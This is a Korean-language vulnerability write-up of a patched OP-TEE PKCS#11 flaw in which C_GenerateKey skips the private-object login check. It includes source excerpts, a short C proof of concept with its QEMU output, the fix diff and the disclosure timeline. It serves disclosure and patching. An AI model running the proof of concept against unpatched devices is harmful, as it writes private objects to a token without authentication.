---
title: "OP-TEE Vulnerability-PKCS#11 C_GenerateKey Login Check Bypass"
excerpt: "OP-TEE PKCS#11 TA의 C_GenerateKey 핸들러 entry_generate_secret()에서 private object 생성에 필요한 login check가 누락되어, unauthenticated session에서 CKA_PRIVATE=TRUE 객체를 생성할 수 있었던 취약점(GHSA-j8x4-j3vr-765p)을 분석한다."
date: 2026-12-30 00:01:00 +0900
categories:
  - Pwn
tags:
  - Pwn/Exploitation
toc: true
toc_label: "목차"
toc_sticky: true
---

## 1. Vulnerability Overview

| Item | Description |
|---|---|
| Advisory | [GHSA-j8x4-j3vr-765p](https://github.com/OP-TEE/optee_os/security/advisories/GHSA-j8x4-j3vr-765p) |
| Component | PKCS#11 TA (`CFG_PKCS11_TA=y`) |
| Vulnerable Function | `entry_generate_secret()` — `ta/pkcs11/src/processing.c` |
| CWE | CWE-862 Missing Authorization, CWE-285 Improper Authorization |
| CVSS v3.1 | 3.3 Low — `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N` |
| Affected / Fixed | 3.12.0 – 4.11.x / 4.12.0 |

## 2. Technical Background

### 2.1. Private Object Login Policy

PKCS#11은 `CKA_PRIVATE=TRUE`인 private object를 User로 로그인한 session에서만 생성하고 접근할 수 있도록 규정한다. OP-TEE PKCS#11 TA에서 이 정책을 강제하는 함수는 `check_access_attrs_against_token()` 하나뿐이다.

```c
/* ta/pkcs11/src/pkcs11_attributes.c */
enum pkcs11_rc check_access_attrs_against_token(struct pkcs11_session *session,
						struct obj_attrs *head)
{
	bool private = true;

	switch (get_class(head)) {
	case PKCS11_CKO_SECRET_KEY:
	case PKCS11_CKO_PRIVATE_KEY:
	...
		private = object_is_private(head);
		break;
	default:
		return PKCS11_CKR_KEY_FUNCTION_NOT_PERMITTED;
	}

	if (private && (pkcs11_session_is_public(session) ||
			pkcs11_session_is_so(session))) {
		DMSG("Private object access from a public or SO session");
		return PKCS11_CKR_USER_NOT_LOGGED_IN;
	}

	return PKCS11_CKR_OK;
}
```
*Listing 1. Private object login check.*

객체 생성 시 호출되는 검사 함수가 하나 더 있다. 이름은 비슷하지만 검사하는 속성이 다르다.

| Function | Enforced Policy | Error |
|---|---|---|
| `check_access_attrs_against_token()` | `CKA_PRIVATE` → User session 필요 | `CKR_USER_NOT_LOGGED_IN` |
| `check_created_attrs_against_token()` | `CKA_TRUSTED` → SO session, `CKA_TOKEN` → R/W session | `CKR_KEY_FUNCTION_NOT_PERMITTED` / `CKR_SESSION_READ_ONLY` |

`check_created_attrs_against_token()`은 `CKA_PRIVATE`를 검사하지 않는다.

### 2.2. `create_object()` Contract

모든 생성 경로는 마지막에 `create_object()`를 호출한다. 이 함수는 속성을 검증하지 않는다. `CKA_TOKEN=TRUE`이면 Secure Storage에 persistent object까지 만든다.

```c
/* ta/pkcs11/src/object.c */
enum pkcs11_rc create_object(void *sess, struct obj_attrs *head,
			     uint32_t *out_handle)
{
	...
	/*
	 * We do not check the key attributes. At this point, key attributes
	 * are expected consistent and reliable.
	 */
	obj = create_obj_instance(head, NULL);
	...
	if (get_bool(obj->attributes, PKCS11_CKA_TOKEN)) {
		...
		res = TEE_CreatePersistentObject(TEE_STORAGE_PRIVATE, ...);
```
*Listing 2. `create_object()` performs no authorization.*

따라서 "속성은 이미 검증되었다"는 것은 **caller가 지켜야 하는 contract**다. 각 진입점은 `create_object()`를 호출하기 전에 두 검사 함수를 모두 호출해야 한다.

## 3. Root Cause Analysis

진입점별로 `create_object()` 직전에 호출하는 검사를 정리하면 Figure 1과 같다.

![PKCS#11 TA 객체 생성 경로별 권한 검사 — C_GenerateKey(entry_generate_secret)만 check_access_attrs_against_token()을 호출하지 않는다](/assets/images/optee-pkcs11-creation-paths.svg){: .align-center .diagram}
*Figure 1. Authorization checks per object creation path.*

정상 경로인 `entry_generate_key_pair()`는 public/private template 각각에 두 검사를 모두 적용한다.

```c
/* ta/pkcs11/src/processing.c — entry_generate_key_pair() */
	rc = check_created_attrs_against_token(session, pub_head);
	...
	rc = check_access_attrs_against_token(session, pub_head);
	...
	rc = check_created_attrs_against_token(session, priv_head);
	...
	rc = check_access_attrs_against_token(session, priv_head);
```
*Listing 3. Reference path: both checks are applied.*

반면 `entry_generate_secret()`의 생성 전 검증은 다음과 같다.

```c
/* ta/pkcs11/src/processing.c — entry_generate_secret() */
	rc = create_attributes_from_template(&head, template, template_size,
					     NULL, PKCS11_FUNCTION_GENERATE,
					     proc_params->id,
					     PKCS11_CKO_UNDEFINED_ID);
	...
	rc = check_created_attrs(head, NULL);
	if (rc)
		goto out;

	rc = check_created_attrs_against_processing(proc_params->id, head);
	if (rc)
		goto out;

	rc = check_created_attrs_against_token(session, head);
	if (rc)
		goto out;

	/* MISSING: check_access_attrs_against_token(session, head) */

	switch (proc_params->id) {
	case PKCS11_CKM_GENERIC_SECRET_KEY_GEN:
	case PKCS11_CKM_AES_KEY_GEN:
		rc = generate_random_key_value(&head);
		...
	}
	...
	rc = create_object(session, head, &obj_handle);
```
*Listing 4. Vulnerable path in `entry_generate_secret()`.*

세 검사 함수 중 어느 것도 `CKA_PRIVATE`와 session login state를 비교하지 않는다. `CKA_PRIVATE`는 client가 template로 지정할 수 있는 boolean이다. 따라서 template의 값이 그대로 최종 객체에 반영되고, `create_object()`는 이를 검증 없이 등록한다.

**Origin.** 결함은 3.12.0 개발 기간에 들어온 두 커밋 사이에서 생겼다. `fa247a2a296e`("Add support for Key Generation")가 `entry_generate_secret()`을 추가했다. 

며칠 뒤 `b68aca61f701`("Check for CKA_PRIVATE when creating objects")이 생성 경로들에 `CKA_PRIVATE` 검사를 추가하면서 이 함수만 누락했다.

참고로 `check_access_attrs_against_token()`은 SO session의 private object 생성도 거부한다. 이 검사가 통째로 빠져 있으므로, 코드상 SO session의 `C_GenerateKey` 역시 private object를 생성할 수 있다.

## 4. Proof of Concept

QEMU(ARMv8) 위의 OP-TEE에서 differential test로 검증했다. 로그인하지 않은 동일한 R/W session에서 같은 `CKA_PRIVATE=TRUE` 요청을 두 진입점으로 보낸다. `C_CreateObject`가 control 역할을 한다.

```c
/* Untrusted CA, public (logged-out) R/W session */
rv = C_OpenSession(slot, CKF_SERIAL_SESSION | CKF_RW_SESSION, NULL, NULL, &s);

CK_ATTRIBUTE gen[] = {
	{ CKA_KEY_TYPE,  &kt,  sizeof kt  },	/* CKK_AES */
	{ CKA_VALUE_LEN, &len, sizeof len },
	{ CKA_PRIVATE,   &T,   sizeof T   },	/* CK_TRUE */
	{ CKA_TOKEN,     &F,   sizeof F   },
};
rv = C_GenerateKey(s, &aes /* CKM_AES_KEY_GEN */, gen, 4, &hk);	/* probe */

CK_ATTRIBUTE cre[] = {
	{ CKA_CLASS,   &cd, sizeof cd },	/* CKO_DATA */
	{ CKA_PRIVATE, &T,  sizeof T  },
	{ CKA_TOKEN,   &F,  sizeof F  },
	{ CKA_VALUE,   val, sizeof(val) - 1 },
};
rv = C_CreateObject(s, cre, 4, &ho);				/* control */
```
*Listing 5. Differential PoC.*

```text
[al3] C_OpenSession (public, NO C_Login) = 0x00000000
[al3] --- BUG PROBE: C_GenerateKey(CKA_PRIVATE=TRUE) in logged-out session ---
[al3] C_GenerateKey(private) = 0x00000000   (correct=CKR_USER_NOT_LOGGED_IN 0x00000101)
[al3] *** AL-3 CONFIRMED: private key CREATED while NOT logged in (h=1) ***
[al3] --- CONTROL: C_CreateObject(CKA_PRIVATE=TRUE) in SAME session ---
[al3] C_CreateObject(private) = 0x00000101   (expected CKR_USER_NOT_LOGGED_IN 0x00000101 = correct)
```

입력이 같은데 결과가 반대다. 다른 조건은 모두 같고 진입점만 다르므로, 누락 지점이 `entry_generate_secret()`임을 확인할 수 있다.

## 5. Security Impact

- **Verified:** unauthenticated R/W session에서 private secret key object가 생성된다.
- **Derived from code:** `check_created_attrs_against_token()`의 `CKA_TOKEN` 조건은 R/W session 여부뿐이다. 따라서 `CKA_TOKEN=TRUE`를 지정하면 Secure Storage에 persistent private object가 생성된다.
- **Not affected:** attribute 조회, find, destroy, crypto operation init 경로는 모두 `check_access_attrs_against_token()`을 적용한다. 따라서 로그인하지 않은 공격자는 생성한 객체를 읽거나 사용할 수 없다(C:N).

정리하면 영향은 token의 private/persistent object store에 대한 unauthorized write(I:L)다. 그리고 다른 모든 생성 경로에서 일관되게 강제되던 login boundary에 하나의 예외가 생긴다.

**Threat model.** OP-TEE [Security Scope](https://optee.readthedocs.io/en/latest/general/security_scope.html#requisites)는 malicious TA를 전제로 한 이슈를 취약점으로 보지 않는다. 이 취약점은 표준 PKCS#11 API만 호출하는 untrusted Normal World CA로 성립하므로 in-scope다.

## 6. Patch Analysis

```diff
--- a/ta/pkcs11/src/processing.c
+++ b/ta/pkcs11/src/processing.c
@@ enum pkcs11_rc entry_generate_secret(struct pkcs11_client *client,
 	rc = check_created_attrs_against_token(session, head);
 	if (rc)
 		goto out;
 
+	rc = check_access_attrs_against_token(session, head);
+	if (rc)
+		goto out;
+
 	/*
 	 * Execute target processing and add value as attribute
```
*Listing 6. Fix.*

`entry_generate_key_pair()`와 동일한 위치에 누락된 검사를 추가한 것으로, 제보 시 제안한 수정과 같다. 패치 후 Listing 5의 probe는 control과 동일하게 `0x101`을 반환한다. Fixes 태그는 메인테이너 판단에 따라 `fa247a2a296e`로 지정되었다.

## 7. Disclosure Timeline

| Date | Event |
|---|---|
| 2026-08-26 | Report (PoC, fix patch 포함) |
| 2026-10-20 | Security issue / severity confirmed |
| 2026-11-26 | Fix and advisory published |

검토와 패치를 진행해 준 OP-TEE 메인테이너 Etienne Carriere와 리뷰어 Rouven Czerwinski께 감사드린다.

## References

- [GHSA-j8x4-j3vr-765p](https://github.com/OP-TEE/optee_os/security/advisories/GHSA-j8x4-j3vr-765p)
- [OP-TEE Security Scope](https://optee.readthedocs.io/en/latest/general/security_scope.html)
- [OP-TEE/optee_os](https://github.com/OP-TEE/optee_os)
- [PKCS #11 Cryptographic Token Interface Base Specification v3.1](https://docs.oasis-open.org/pkcs11/pkcs11-spec/v3.1/pkcs11-spec-v3.1.html)
